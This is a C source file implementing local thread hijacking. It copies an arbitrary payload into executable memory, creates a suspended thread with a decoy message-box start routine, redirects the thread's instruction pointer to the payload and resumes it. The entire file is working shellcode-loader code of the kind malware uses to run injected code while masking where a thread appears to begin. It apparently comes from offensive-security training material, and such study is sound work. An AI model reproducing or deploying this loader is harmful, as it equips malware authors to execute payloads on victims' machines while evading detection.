#include "LocalThreadHIjacking.h"

VOID PayloadStartRoutine(VOID)
{

	MessageBoxW(NULL, L"Hello From Local Thread Hijacking!", L"Thread Hijacking", (MB_OK | MB_ICONEXCLAMATION));
	return;

}

BOOLEAN
LocalThreadHijacking
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	BOOL	State			= TRUE;

	HANDLE  ThreadHandle	= NULL;
	PVOID	PayloadBuffer	= NULL;

	DWORD	BytesWritten	= 0;
	DWORD	OldProtection	= 0;

	CONTEXT ThreadContext	= { .ContextFlags = CONTEXT_ALL };

	if ((PayloadBuffer = VirtualAlloc(NULL, PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) == NULL)
	{
		PRINT_ERROR("VirtualAlloc");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Payload Address: [0x%p]", PayloadBuffer);

	RtlCopyMemory(PayloadBuffer, Payload, PayloadSize);

	INFO("Copied %zu Bytes to Payload Buffer", PayloadSize);

	if (!VirtualProtect(PayloadBuffer, PayloadSize, PAGE_EXECUTE_READ, &OldProtection))
	{
		PRINT_ERROR("VirtualProtect");
		State = FALSE; goto _END_FUNC;
	}

	if ((ThreadHandle = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)&PayloadStartRoutine, NULL, CREATE_SUSPENDED, NULL)) == NULL)
	{
		PRINT_ERROR("CreateThread");
		State = FALSE; goto _END_FUNC;
	}

	if (!GetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("GetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	ThreadContext.Rip = (DWORD64)PayloadBuffer;

	INFO("RIP --> [0x%p]", ThreadContext.Rip);

	if (!SetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("SetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Waiting...");

	ResumeThread(ThreadHandle);

	WaitForSingleObject(ThreadHandle, INFINITE);

_END_FUNC:

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return State;

}